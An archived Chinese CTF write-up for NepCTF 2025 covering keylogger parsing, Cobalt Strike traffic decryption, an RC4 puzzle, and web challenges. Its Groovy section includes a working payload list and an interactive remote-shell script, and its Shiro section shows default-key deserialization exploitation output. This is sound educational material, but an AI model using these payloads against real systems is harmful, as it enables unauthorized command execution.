---
title: NepCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/NepCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: NepCTF 2025 writeup 涵盖 Linux 键盘日志解析、Cobalt Strike 流量解密与任务提取、Groovy 表达式注入、Shiro 反序列化漏洞利用、S7Comm 协议恶意流量分析与 PLC 数据恢复等
  CTF 实战技术。
license: 版权归原作者所有
content_hash: sha256:49743022f7b4eec2588d4add7091177b42558e6da009e9df97f591c9ee9d9c89
---

> **原文标题**：NepCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/NepCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

## NepBotEvent

### Challenge

> 最近总觉得NepBot不对劲，邀请函生成速度慢也就算了，以至于`/home/Nepnep/`目录下都被创建了`flag.txt`，吓得他赶紧拔网线跑路。经过初步排查，Neper在他的机器上发现了一个神秘的键盘记录器（Keylogger）残留痕迹！
>
> 虽然恶意程序已被清除，但攻击者究竟掌握了哪些敏感信息？NepBOT的账号有没有被窃？他的“数据库”是不是也暴露了？请你协助分析泄露的数据库名。flag格式例如：`NepCTF{数据库名}`

### Solution

文件内容呈现出明显的重复的块状结构（如下图）。通过观察重复出现的字节序列，可以初步推断记录是定长的，并且长度为24字节。同时整个文件的大小为30648字节，发现30648能被24整除，这印证了前面的猜想，一个记录块的大小很可能是24字节。

![NepCTF2025-1](./images/01.webp)

文件开头有字节序列`B7 43 83 68`，这看起来像一个32位的数值。如果将其作为小端整数`0x688343B7`解析并尝试作为Unix时间戳转换，会得到一个日期`2025-07-25 16:43:37`。由于比赛开始时间为`2025-07-25 19:00:00`，很显然这个猜想也是正确的。因此这个二进制文件就是原始的Linux键盘事件流记录。

解析脚本如下：

python

```python
1import struct
2from datetime import datetime
3
4# Linux /usr/include/linux/input-event-codes.h 的部分键码映射
5KEY_MAP = {
6    1: '[ESC]', 2: '1', 3: '2', 4: '3', 5: '4', 6: '5', 7: '6', 8: '7', 9: '8', 10: '9', 11: '0',
7    12: '-', 13: '=', 14: '[BACKSPACE]', 15: '[TAB]', 16: 'q', 17: 'w', 18: 'e', 19: 'r', 20: 't',
8    21: 'y', 22: 'u', 23: 'i', 24: 'o', 25: 'p', 26: '[', 27: ']', 28: '[ENTER]', 29: '[L_CTRL]',
9    30: 'a', 31: 's', 32: 'd', 33: 'f', 34: 'g', 35: 'h', 36: 'j', 37: 'k', 38: 'l', 39: ';',
10    40: "'", 41: '`', 42: '[L_SHIFT]', 43: '\\', 44: 'z', 45: 'x', 46: 'c', 47: 'v', 48: 'b',
11    49: 'n', 50: 'm', 51: ',', 52: '.', 53: '/', 54: '[R_SHIFT]', 55: '[KP*]', 56: '[L_ALT]',
12    57: ' ', 58: '[CAPS_LOCK]', 59: '[F1]', 60: '[F2]', 61: '[F3]', 62: '[F4]', 63: '[F5]',
13    64: '[F6]', 65: '[F7]', 66: '[F8]', 67: '[F9]', 68: '[F10]', 69: '[NUM_LOCK]',
14    70: '[SCROLL_LOCK]', 96: '[KP_ENTER]', 97: '[R_CTRL]', 98: '[KP_/]', 100: '[R_ALT]',
15    102: '[HOME]', 103: '[UP]', 104: '[PGUP]', 105: '[LEFT]', 106: '[RIGHT]', 107: '[END]',
16    108: '[DOWN]', 109: '[PGDN]', 110: '[INSERT]', 111: '[DELETE]', 125: '[WIN_KEY]'
17}
18
19SHIFT_MAP = {
20    '`': '~', '1': '!', '2': '@', '3': '#', '4': '$', '5': '%', '6': '^', '7': '&', '8': '*', '9': '(',
21    '0': ')', '-': '_', '=': '+', '[': '{', ']': '}', '\\': '|', ';': ':', "'": '"', ',': '<', '.': '>',
22    '/': '?'
23}
24
25def analyze_linux_input_log(filepath):
26    """
27    解析基于Linux input_event结构的文件
28    """
29    try:
30        with open(filepath, 'rb') as f:
31            data = f.read()
32    except FileNotFoundError:
33        print(f"错误: 文件未找到 '{filepath}'")
34        return
35
36    record_size = 24
37    records_count = len(data) // record_size
38
39    print(f"成功读取文件: {filepath} ({len(data)} 字节)")
40    print(f"解析 {records_count} 条Linux input_event记录。\n")
41    print("-" * 80)
42
43    shift_pressed = False
44    output = ""
45    last_ts_sec = 0
46
47    for i in range(records_count):
48        offset = i * record_size
49        try:
50            # < : Little-endian
51            # L : tv_sec (unsigned long, 4 or 8 bytes, let's assume 8 for 64-bit with padding)
52            # Q : tv_usec (unsigned long long, 8 bytes)
53            # H : type (unsigned short, 2 bytes)
54            # H : code (unsigned short, 2 bytes)
55            # i : value (signed int, 4 bytes)
56            # We use QQHHi to match 8+8+2+2+4 = 24 bytes
57            tv_sec, tv_usec, ev_type, ev_code, ev_value = \
58                struct.unpack_from('<QQHHi', data, offset)
59
60        except struct.error as e:
61            print(f"\n错误: 无法在偏移量 {offset} 处解包记录: {e}")
62            continue
63
64        # 仅处理按键事件 (EV_KEY = 1)
65        if ev_type == 1:
66            if ev_code in [42, 54]: # KEY_LEFTSHIFT or KEY_RIGHTSHIFT
67                shift_pressed = (ev_value == 1 or ev_value == 2) # 1=press, 2=repeat
68                continue
69
70            # 只在按键被按下或重复时记录
71            if ev_value == 1 or ev_value == 2:
72                char = KEY_MAP.get(ev_code, f'[KEY_0x{ev_code:X}]')
73
74                # 处理Shift键
75                if shift_pressed:
76                    if len(char) == 1 and char.isalpha():
77                        output += char.upper()
78                    else:
79                        output += SHIFT_MAP.get(char, char)
80                else:
81                    output += char
82
83        # 同步事件 (EV_SYN = 0) 通常表示一次完整输入动作的结束
84        elif ev_type == 0:
85            if output:
86                # 打印时间戳（仅当秒数变化时）
87                if tv_sec != last_ts_sec:
88                    dt = datetime.fromtimestamp(tv_sec)
89                    print(f"\n--- {dt.strftime('%Y-%m-%d %H:%M:%S')} ---")
90                    last_ts_sec = tv_sec
91
92                print(output.replace("[ENTER]", "\n"), end="")
93                output = ""
94
95    # 打印文件中最后未同步的内容
96    if output:
97        print(output.replace("[ENTER]", "\n"))
98
99    print("\n" + "-" * 80)
100    print("分析完成。")
101
102
103if __name__ == "__main__":
104    log_file = "NepBot_keylogger"
105    analyze_linux_input_log(log_file)
```

下面是运行结果中的关键部分：

text

```
1--- 2025-07-25 16:44:23 ---
2[BACKSPACE]N
3--- 2025-07-25 16:44:24 ---
4epC
5--- 2025-07-25 16:44:25 ---
6TF
7--- 2025-07-25 16:44:26 ---
8-
9--- 2025-07-25 16:44:27 ---
1020
11--- 2025-07-25 16:44:28 ---
122
13--- 2025-07-25 16:44:29 ---
1450725
15--- 2025-07-25 16:44:32 ---
16-
17--- 2025-07-25 16:44:33 ---
18114
19--- 2025-07-25 16:44:34 ---
20514
21--- 2025-07-25 16:44:36 ---
22;
```

拼起来即可得到flag

flag

```
🚩NepCTF{NepCTF-20250725-114514}
```

## 客服小美

### Challenge

> 2025年的一个午后，客服小美满怀期待地点开了那封标题为“关于2025年部分节假日安排”的邮件，结果嘛……你懂的，套路来了！作为应急响应界的“技术侦探”，现在轮到你出手啦！你的任务是找出被控机器的用户名、揪出那个偷偷通信的钓鱼木马地址，顺便看看有没有啥敏感信息被顺走。快来动动脑，展现你破案如神的本领吧！flag格式例如：`NepCTF{xiaomei_8.8.8.8:11451_secret}`
>
> [大附件下载](https://pan.baidu.com/s/1CEng75OlxJCyACapKHEMkQ?pwd=Peak)

### Solution

先找出恶意程序的文件名

![NepCTF2025-2](./images/02.webp)

然后找到目录

![NepCTF2025-3](./images/03.webp)

得到被控机器的用户名`JohnDoe`

恶意文件`关于2025年部分节假日安排的通知.exe`就在桌面`M:\forensic\files\ROOT\Users\JohnDoe\Desktop`

用云沙箱分析[奇安信情报沙箱](https://sandbox.ti.qianxin.com/sandbox/page/detail?type=file&id=AZhCLI7jONZSmF3-ExWT)、[微步在线云沙箱](https://s.threatbook.com/report/file/cd3b50fadcdef1aaf03544bccfb10186e8d86a578817e93e9b2c7d23e4b24e6d)，发现是Cobalt Strike

![NepCTF2025-4](./images/04.webp)

分析流量得到 C2 服务器的 IP `192.168.27.132`，端口`12580`

![NepCTF2025-5](./images/05.webp)

把这个进程的内存 dump 出来得到 `pid.6492.dmp`

找到这个开源项目[DidierStevensSuite/cs-extract-key.py at master · DidierStevens/DidierStevensSuite](https://github.com/DidierStevens/DidierStevensSuite/blob/master/cs-extract-key.py)

用第103条流量的内容暴力破解找到下行通信的密钥组:

text

```
1python cs-extract-key.py -t 0253784ee86d3fc54693bb7ee14f40d64700446a4604ca0054103ba84e1a831d2a369c501e2a2522abdd9f5fe7652a16fd242669f6b10fb52e8b2b032a7ae00f6b25a8cecdffde72dadf1a18c1225f92 pid.6492.dmp
```

输出：

text

```
1File: pid.6492.dmp
2Searching for AES and HMAC keys
3Found 2 instance(s) of string sha256\x00
4Searching after sha256\x00 string (0x61a44)
5AES key position: 0x00068c60
6AES Key:  a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7 ...O.j..'...^... 82.200000
7HMAC key position: 0x00068c70
8HMAC Key: 35d34ac8778482751682514436d71e09
9SHA256 raw key: 35d34ac8778482751682514436d71e09:a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7
10AES key position: 0x000ffaa7
11AES Key:  4df048894c242033c9ff1592a5000048 M.H.L$ 3.......H 89.266667
12Searching for raw key
13Searching after sha256\x00 string (0x27ee2f4)
14Searching for raw key
```

上行通信使用另一套不同的密钥组，用同样的方法获取：

text

```
1python cs-extract-key.py -c 00000050350ca7f4379f30cc9d6d671db886d360691c74467156e60e8356725ae2f3b880b302ea8b5556df10324e86e53ecb84046646a1758e9cb8c7fca42d660617be467627abcc3c0ce3bd3e93c02fffcb4d3a pid.6492.dmp
```

输出：

text

```
1File: pid.6492.dmp
2Searching for AES and HMAC keys
3Found 2 instance(s) of string sha256\x00
4Searching after sha256\x00 string (0x61a44)
5AES key position: 0x00068c60
6AES Key:  a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7 ...O.j..'...^... 82.200000
7HMAC key position: 0x00068c70
8HMAC Key: 35d34ac8778482751682514436d71e09
9SHA256 raw key: 35d34ac8778482751682514436d71e09:a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7
10Searching for raw key
11Searching after sha256\x00 string (0x27ee2f4)
12Searching for raw key
```

后面参考这篇文章[Cobalt Strike流量解密 - 1cePeak](https://1cepeak.cn/posts/cobaltstrike-traffic-analysis/)，使用到的项目[WBGlIl/CS_Decrypt](https://github.com/WBGlIl/CS_Decrypt/)

hex数据使用base64编码

![NepCTF2025-6](./images/06.webp)

再调用`CS_Task_AES_Decrypt.py`[CS_Decrypt/CS_Task_AES_Decrypt.py at main · WBGlIl/CS_Decrypt](https://github.com/WBGlIl/CS_Decrypt/blob/main/CS_Task_AES_Decrypt.py)来解密执行的命令

python

```python
1'''
2cobaltstrike任务解密
3'''
4import hmac
5import binascii
6import base64
7import struct
8
9import hexdump
10from Crypto.Cipher import AES
11
12def compare_mac(mac, mac_verif):
13	if mac == mac_verif:
14		return True
15	if len(mac) != len(mac_verif):
16		print
17		"invalid MAC size"
18		return False
19
20	result = 0
21
22	for x, y in zip(mac, mac_verif):
23		result |= x ^ y
24
25	return result == 0
26
27
28def decrypt(encrypted_data, iv_bytes, signature, shared_key, hmac_key):
29	if not compare_mac(hmac.new(hmac_key, encrypted_data, digestmod="sha256").digest()[0:16], signature):
30		print("message authentication failed")
31		return
32
33	cypher = AES.new(shared_key, AES.MODE_CBC, iv_bytes)
34	data = cypher.decrypt(encrypted_data)
35	return data
36
37
38def readInt(buf):
39	return struct.unpack('>L', buf[0:4])[0]
40
41# 接收到的任务数据
42shell_whoami= "AlN4TuhtP8VGk7t+4U9A1kcARGpGBMoAVBA7qE4agx0qNpxQHiolIqvdn1/nZSoW/SQmafaxD7UuiysDKnrgD2slqM7N/95y2t8aGMEiX5I="
43
44if __name__ == "__main__":
45	# key源自Beacon_metadata_RSA_Decrypt.py
46	SHARED_KEY = binascii.unhexlify("a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7")
47	HMAC_KEY = binascii.unhexlify("35d34ac8778482751682514436d71e09")
48
49	enc_data = base64.b64decode(shell_whoami)
50	print("数据总长度:{}".format(len(enc_data)))
51	signature = enc_data[-16:]
52	encrypted_data = enc_data[:-16]
53
54	iv_bytes = bytes("abcdefghijklmnop",'utf-8')
55
56	dec = decrypt(encrypted_data,iv_bytes,signature,SHARED_KEY,HMAC_KEY)
57
58	counter = readInt(dec)
59	print("时间戳:{}".format(counter))
60
61	decrypted_length = readInt(dec[4:])
62	print("任务数据包长度:{}".format(decrypted_length))
63
64	data = dec[8:len(dec)]
65	print("任务Data")
66	print(hexdump.hexdump(data))
67
68	# 任务标志
69	Task_Sign=data[0:4]
70	print("Task_Sign:{}".format(Task_Sign))
71
72	# 实际的任务数据长度
73	Task_file_len = int.from_bytes(data[4:8], byteorder='big', signed=False)
74	print("Task_file:{}".format(Task_file_len))
75
76	with open('data.bin', 'wb') as f:
77		f.write(data[8:Task_file_len])
78
79	print(hexdump.hexdump(data[Task_file_len:]))
```

运行得到：

text

```
1数据总长度:80
2时间戳:1736753536
3任务数据包长度:46
4任务Data
500000000: 00 00 00 4E 00 00 00 26  00 00 00 09 25 43 4F 4D  ...N...&....%COM
600000010: 53 50 45 43 25 00 00 00  13 20 2F 43 20 74 79 70  SPEC%.... /C typ
700000020: 65 20 73 65 63 72 65 74  2E 74 78 74 00 00 41 41  e secret.txt..AA
800000030: 41 41 41 41 41 41 41 41                           AAAAAAAA
9None
10Task_Sign:b'\x00\x00\x00N'
11Task_file:38
1200000000: 65 74 2E 74 78 74 00 00  41 41 41 41 41 41 41 41  et.txt..AAAAAAAA
1300000010: 41 41                                             AA
14None
```

发现这里启动一个新的 cmd.exe 进程，用它来读取并显示一个名为 secret.txt 的文件的内容，然后关闭这个 cmd.exe 进程

![NepCTF2025-7](./images/07.webp)

因此只要解密紧跟在 #103 之后的那个 POST 请求 #110 即可得到 secret.txt 的内容

解密hex数据，进行base64编码

![NepCTF2025-8](./images/08.webp)

然后再使用`Beacon_Task_return_AES_Decrypt.py`[CS_Decrypt/Beacon_Task_return_AES_Decrypt.py at main · WBGlIl/CS_Decrypt](https://github.com/WBGlIl/CS_Decrypt/blob/main/Beacon_Task_return_AES_Decrypt.py)来解密

python

```python
1# -*- coding: utf-8 -*-
2
3'''
4Beacon任务执行结果解密
5'''
6import hmac
7import binascii
8import base64
9import struct
10import hexdump
11from Crypto.Cipher import AES
12
13def compare_mac(mac, mac_verif):
14	if mac == mac_verif:
15		return True
16	if len(mac) != len(mac_verif):
17		print
18		"invalid MAC size"
19		return False
20
21	result = 0
22
23	for x, y in zip(mac, mac_verif):
24		result |= x ^ y
25
26	return result == 0
27
28def decrypt(encrypted_data, iv_bytes, signature, shared_key, hmac_key):
29	if not compare_mac(hmac.new(hmac_key, encrypted_data, digestmod="sha256").digest()[0:16], signature):
30		print("message authentication failed")
31		return
32
33	cypher = AES.new(shared_key, AES.MODE_CBC, iv_bytes)
34	data = cypher.decrypt(encrypted_data)
35	return data
36
37# key源自Beacon_metadata_RSA_Decrypt.py
38SHARED_KEY = binascii.unhexlify("a6f4a04f8a6aa5ff27a5bcdd5ef3b9a7")
39HMAC_KEY = binascii.unhexlify("35d34ac8778482751682514436d71e09")
40
41encrypt_data="AAAAUDUMp/Q3nzDMnW1nHbiG02BpHHRGcVbmDoNWclri87iAswLqi1VW3xAyToblPsuEBGZGoXWOnLjH/KQtZgYXvkZ2J6vMPAzjvT6TwC//y006"
42
43encrypt_data=base64.b64decode(encrypt_data)
44
45encrypt_data_length=encrypt_data[0:4]
46
47encrypt_data_length=int.from_bytes(encrypt_data_length, byteorder='big', signed=False)
48
49encrypt_data_l = encrypt_data[4:len(encrypt_data)]
50
51data1=encrypt_data_l[0:encrypt_data_length-16]
52signature=encrypt_data_l[encrypt_data_length-16:encrypt_data_length]
53iv_bytes = bytes("abcdefghijklmnop",'utf-8')
54
55dec=decrypt(data1,iv_bytes,signature,SHARED_KEY,HMAC_KEY)
56
57
58counter = dec[0:4]
59counter=int.from_bytes(counter, byteorder='big', signed=False)
60print("counter:{}".format(counter))
61
62dec_length = dec[4:8]
63dec_length=int.from_bytes(dec_length, byteorder='big', signed=False)
64print("任务返回长度:{}".format(dec_length))
65
66de_data= dec[8:len(dec)]
67Task_type=de_data[0:4]
68Task_type=int.from_bytes(Task_type, byteorder='big', signed=False)
69print("任务输出类型:{}".format(Task_type))
70
71# print(de_data[4:dec_length].decode('utf-8'))
72print(de_data[4:dec_length])
73
74print(hexdump.hexdump(dec))
```

运行得到：

text

```
1counter:4
2任务返回长度:40
3任务输出类型:30
4b'5c1eb2c4-0b85-491f-8d50-4e965b9d8a43'
500000000: 00 00 00 04 00 00 00 28  00 00 00 1E 35 63 31 65  .......(....5c1e
600000010: 62 32 63 34 2D 30 62 38  35 2D 34 39 31 66 2D 38  b2c4-0b85-491f-8
700000020: 64 35 30 2D 34 65 39 36  35 62 39 64 38 61 34 33  d50-4e965b9d8a43
800000030: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
9None
```

组合起来得到flag：

flag

```
🚩NepCTF{JohnDoe_192.168.27.132:12580_5c1eb2c4-0b85-491f-8d50-4e965b9d8a43}
```

## SpeedMino

### Challenge

> Welcome to SpeedMino! Reach 2600.00 to get FLAG
>
> Also, there is a SECRET FLAG you need to REVERSE it.

### Solution

![NepCTF2025-9](./images/09.webp)

其实就是个zip压缩包，解压之后拿到main.lua直接在此基础上修改代码，留下核心的解密部分稍微改改运行一下就出结果了

Lua环境下载[Download lua-5.4.2_Win64_bin.zip (LuaBinaries)](<https://sourceforge.net/projects/luabinaries/files/5.4.2/Tools> Executables/lua-5.4.2_Win64_bin.zip/download)

lua

```lua
1local function KSA()
2    local key = "Speedmino Created By MrZ and modified by zxc"
3    local key_len = #key
4    local S = {}
5    for i = 0, 255 do
6        S[i] = i
7    end
8    local j = 0
9    for i = 0, 255 do
10        j = (j + S[i] + string.byte(key, i % key_len +1 , i % key_len +1)) % 256
11        S[i], S[j] = S[j], S[i]
12    end
13    return S
14end
15
16local function tableToStr(text)
17    local text_len = text[0]
18    local outstring = ""
19    local c
20    for i = 1, text_len do
21        c = text[i]
22        if c < 32 or c >= 127 then
23            outstring = outstring .. "#"
24        else
25            outstring = outstring .. string.char(c)
26        end
27    end
28    return outstring
29end
30
31local secretBox = KSA()
32local secret_i = 0
33local secret_j = 0
34local youwillget = {187,24,5,131,58,243,176,235,179,159,170,155,201,23,6,3,210,27,113,11,161,94,245,41,29,43,199,8,200,252,86,17,72,177,52,252,20,74,111,53,28,6,190,108,47,16,237,148,82,253,148,6}
35youwillget[0] = #youwillget
36
37local function calcData(text_table)
38    local K = {}
39    local text_len = text_table[0]
40    K[0] = text_len
41    for n = 1, text_len do
42
43        secret_i = (secret_i + 1) % 256
44        secret_j = (secret_j + secretBox[secret_i]) % 256
45
46        secretBox[secret_i], secretBox[secret_j] = secretBox[secret_j], secretBox[secret_i]
47        K[n] = (text_table[n] + secretBox[(secretBox[secret_i] + secretBox[secret_j]) % 256]) % 256
48    end
49    return K
50end
51
52local dummy_table = {}
53dummy_table[0] = 55
54for i = 1, 55 do
55    dummy_table[i] = 0
56end
57calcData(dummy_table)
58
59for i = 1, 2600 do
60    youwillget = calcData(youwillget)
61end
62
63local final_message = tableToStr(youwillget)
64print(final_message)
```

运行得到flag

flag

```
🚩NepCTF{You_ARE_SpeedMino_GRAND-MASTER_ROUNDS!_TGLKZ}
```

## 问卷

还以为是填完给flag，结果瞎填完了没给flag倒回来看才发现flag在问卷开头。。。（orz后来认真填了

flag

```
🚩NepCTF{W3lcome2025NepCTF_SeeYouNexT2026!}
```

# Web

## easyGooGooVVVY

### Challenge

> 高松灯是一名java安全初学者，最近她在看groovy表达式注入。。。

### Solution

这题AI一把梭了

让AI写一个脚本用于并发地测试一系列预设的 Groovy payload （这个也是让AI写的）尝试找到一个能够成功执行命令的 payload

一旦找到可用的 payload 就立即停止扫描，然后利用这个 payload 让我交互

python

```python
1import asyncio
2import aiohttp
3import sys
4
5# --- 配置区 ---
6URL = "https://nepctf31-y6w3-pjmd-y50k-6n6r0yvr2456.nepctf.com/run"
7PAYLOADS = [
8    '"id".execute().text',
9    '("i"+"d").execute().text',
10    '["i","d"].join("").execute().text',
11    "['/bin/sh', '-c', 'id'].execute().text",
12    'new ProcessBuilder("id").start().text',
13    'this.class.forName("java.lang.Runtime").getRuntime().exec("id").getText()',
14    "Class.forName('java.lang.ProcessBuilder').getConstructor([String[].class]).newInstance((Object) ['id'] as String[]).start().text",
15    '@groovy.transform.ASTTest(value={ assert "id".execute().text }) ""',
16    'String.metaClass.execute = { -> "id".execute().text }; "".execute()',
17    '{-> "id".execute().text}()',
18]
19
20# --- 脚本主逻辑 ---
21
22async def send_command(session: aiohttp.ClientSession, payload: str):
23    """发送单个命令并返回结果"""
24    headers = {'Content-Type': 'text/plain'}
25    try:
26        async with session.post(URL, data=payload, headers=headers, timeout=10) as response:
27            return await response.text()
28    except Exception as e:
29        return f"请求失败: {e}"
30
31async def test_payload(session: aiohttp.ClientSession, payload: str, rce_found_event: asyncio.Event, found_payload_info: dict):
32    """测试单个payload，如果成功则设置事件"""
33    if rce_found_event.is_set():
34        return
35
36    result = await send_command(session, payload)
37
38    if "uid=" in result and "gid=" in result:
39        if not rce_found_event.is_set():
40            print("\n" + "="*50)
41            print(">>>  🎉 成功！找到可用的 RCE Payload!  🎉")
42            print(f">>>  Payload: {payload}")
43            print(f">>>  响应: {result.strip()}")
44            print("="*50 + "\n")
45            found_payload_info['payload'] = payload
46            rce_found_event.set()
47
48async def interactive_shell(session: aiohttp.ClientSession, working_payload: str):
49    """启动一个交互式 shell 来发送命令"""
50
51    # ####################################################################
52    # #  关键改动在这里！                                                #
53    # #  我们现在尝试替换多种可能的命令模式                              #
54    # ####################################################################
55    payload_template = None
56    command_patterns_to_replace = [
57        '("i"+"d")',          # 对应 ("i"+"d").execute().text
58        '"id"',               # 对应 "id".execute().text
59        '["i","d"]',          # 对应 ["i","d"].join("").execute().text
60        "['/bin/sh', '-c', 'id']", # 对应 ...
61        # 注意：这里的替换逻辑是简单的字符串替换，可能需要根据具体payload微调。
62        # 例如，对于ASTTest，可能需要替换里面的 "id"
63    ]
64
65    # 尝试自动创建模板
66    for pattern in command_patterns_to_replace:
67        if pattern in working_payload:
68            # 对于拼接字符串，我们需要用 "{cmd}" 替换，让它成为一个 Groovy 变量
69            # 对于其他情况，我们可能需要用 '"{cmd}"' 替换，让它成为一个字符串
70            # 这里我们统一用 '"{cmd}"'，这在大多数情况下更通用
71            # payload_template = working_payload.replace(pattern, '"{cmd}"')
72            # 修正：对于 ("i"+"d") 这种，应该替换成 ("{cmd}")
73            if pattern == '("i"+"d")':
74                payload_template = working_payload.replace(pattern, '("{cmd}")')
75            else:
76                 payload_template = working_payload.replace(pattern, '"{cmd}"')
77
78            break
79
80    # 如果自动创建失败，则进入手动模式
81    if not payload_template:
82         print(f"[!] 警告：无法自动创建命令模板。")
83         print(f"[!] 成功的 Payload 是: {working_payload}")
84         manual_cmd_part = input("[?] 请**精确**输入上面Payload中代表命令的部分进行替换 (例如: \"i\"+\"d\" ): ")
85         if manual_cmd_part:
86             payload_template = working_payload.replace(manual_cmd_part, '"{cmd}"')
87         else:
88             print("[!] 输入为空，无法创建模板，退出。")
89             return
90
91
92    print("--- 开启交互式 RCE 终端 ---")
93    print("输入 'exit' 或 'quit' 退出。")
94    print(f"使用的 Payload 模板: {payload_template}\n")
95
96    while True:
97        try:
98            cmd = input("[RCE Shell] $ ")
99            if cmd.lower() in ['exit', 'quit']:
100                print("终端已退出。")
101                break
102            if not cmd:
103                continue
104
105            # 将用户输入的命令填入模板，转义双引号防止注入破坏
106            safe_cmd = cmd.replace('"', '\\"')
107            final_payload = payload_template.format(cmd=safe_cmd)
108
109            print("...发送中...")
110            response_text = await send_command(session, final_payload)
111            print("\n--- [服务器响应] ---\n" + response_text.strip() + "\n" + "-"*20 + "\n")
112
113        except KeyboardInterrupt:
114            print("\n终端已退出。")
115            break
116        except Exception as e:
117            print(f"发生错误: {e}")
118
119async def main():
120    rce_found_event = asyncio.Event()
121    found_payload_info = {'payload': None}
122    async with aiohttp.ClientSession() as session:
123        print("--- 开始并发扫描 Payload ---")
124        tasks = [test_payload(session, p, rce_found_event, found_payload_info) for p in PAYLOADS]
125        await asyncio.gather(*tasks)
126
127        if found_payload_info['payload']:
128            await interactive_shell(session, found_payload_info['payload'])
129        else:
130            print("\n--- 扫描完成 ---")
131            print("[!] 未能在列表中找到可用的 RCE Payload。")
132
133if __name__ == "__main__":
134    if sys.platform == "win32":
135        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
136
137    asyncio.run(main())
```

拿到shell之后在环境变量找到flag

text

```
1--- 开始并发扫描 Payload ---
2
3==================================================
4>>>  🎉 成功！找到可用的 RCE Payload!  🎉
5>>>  Payload: this.class.forName("java.lang.Runtime").getRuntime().exec("id").getText()
6>>>  响应: uid=1000(app) gid=1000(app) groups=1000(app)
7==================================================
8
9--- 开启交互式 RCE 终端 ---
10输入 'exit' 或 'quit' 退出。
11使用的 Payload 模板: this.class.forName("java.lang.Runtime").getRuntime().exec("{cmd}").getText()
12
13[RCE Shell] $ pwd
14...发送中...
15
16--- [服务器响应] ---
17/app
18--------------------
19
20[RCE Shell] $ env
21...发送中...
22
23--- [服务器响应] ---
24PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/lib/jvm/java-1.8-openjdk/jre/bin:/usr/lib/jvm/java-1.8-openjdk/bin
25HOSTNAME=ret2shell-29-485-1753533036
26LANG=C.UTF-8
27JAVA_HOME=/usr/lib/jvm/java-1.8-openjdk/jre
28JAVA_VERSION=8u212
29JAVA_ALPINE_VERSION=8.212.04-r0
30FLAG=flag{dd620e79-67c3-3db2-2a85-48560d35ec04}
31KUBERNETES_PORT_443_TCP_PORT=443
32KUBERNETES_PORT_443_TCP_ADDR=10.43.0.1
33KUBERNETES_SERVICE_HOST=10.43.0.1
34KUBERNETES_SERVICE_PORT=443
35KUBERNETES_SERVICE_PORT_HTTPS=443
36KUBERNETES_PORT=tcp://10.43.0.1:443
37KUBERNETES_PORT_443_TCP=tcp://10.43.0.1:443
38KUBERNETES_PORT_443_TCP_PROTO=tcp
39HOME=/home/app
40LD_LIBRARY_PATH=/usr/lib/jvm/java-1.8-openjdk/jre/lib/amd64/server:/usr/lib/jvm/java-1.8-openjdk/jre/lib/amd64:/usr/lib/jvm/java-1.8-openjdk/jre/../lib/amd64
41--------------------
42
43[RCE Shell] $
```

![NepCTF2025-10](./images/10.webp)

flag

```
🚩flag{dd620e79-67c3-3db2-2a85-48560d35ec04}
```

## RevengeGooGooVVVY

### Challenge

> 稍微模拟一下real环境。题目不出网，没有给出完整jar，请根据题目环境和信息思考附件关联性并进行进一步探索。 有人指示我来复仇了 好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧好想成为人类🐧🐧🐧

### Solution

还是那个payload。。。难绷

text

```
1this.class.forName("java.lang.Runtime").getRuntime().exec("env").getText()
```

![NepCTF2025-11](./images/11.webp)

flag

```
🚩NepCTF{de5ab12d-d602-e757-2dfb-bd1f5bc9983c}
```

## JavaSeri

### Challenge

> 路由带上login.jsp

### Solution

工具一把梭

![NepCTF2025-12](./images/12.webp)

text

```
1[++] 存在shiro框架！
2[++] 找到key：kPH+bIxk5D2deZiIxcaaaA==
3[+] 爆破结束
4[-] 测试:CommonsBeanutils1  回显方式: AllEcho
5[-] 测试:CommonsBeanutils1  回显方式: TomcatEcho
6[-] 测试:CommonsBeanutils1  回显方式: SpringEcho
7[-] 测试:CommonsBeanutils1_183  回显方式: AllEcho
8[-] 测试:CommonsBeanutils1_183  回显方式: TomcatEcho
9[-] 测试:CommonsBeanutils1_183  回显方式: SpringEcho
10[-] 测试:CommonsCollections2  回显方式: AllEcho
11[-] 测试:CommonsCollections2  回显方式: TomcatEcho
12[-] 测试:CommonsCollections2  回显方式: SpringEcho
13[-] 测试:CommonsCollections3  回显方式: AllEcho
14[-] 测试:CommonsCollections3  回显方式: TomcatEcho
15[-] 测试:CommonsCollections3  回显方式: SpringEcho
16[-] 测试:CommonsCollectionsK1  回显方式: AllEcho
17[-] 测试:CommonsCollectionsK1  回显方式: TomcatEcho
18[-] 测试:CommonsCollectionsK1  回显方式: SpringEcho
19[-] 测试:CommonsCollectionsK2  回显方式: AllEcho
20[-] 测试:CommonsCollectionsK2  回显方式: TomcatEcho
21[-] 测试:CommonsCollectionsK2  回显方式: SpringEcho
22[-] 测试:CommonsBeanutilsString  回显方式: AllEcho
23[-] 测试:CommonsBeanutilsString  回显方式: TomcatEcho
24[-] 测试:CommonsBeanutilsString  回显方式: SpringEcho
25[++] 发现构造链:CommonsBeanutilsString_183  回显方式: AllEcho
26[++] 请尝试进行功能区利用。
```

还是在环境变量

![NepCTF2025-13](./images/13.webp)

flag

```
🚩flag{924a3f0d-e035-1180-be46-9bb33b215d03}
```

# ICS

## Factory - 水罐 SIEM

### Challenge

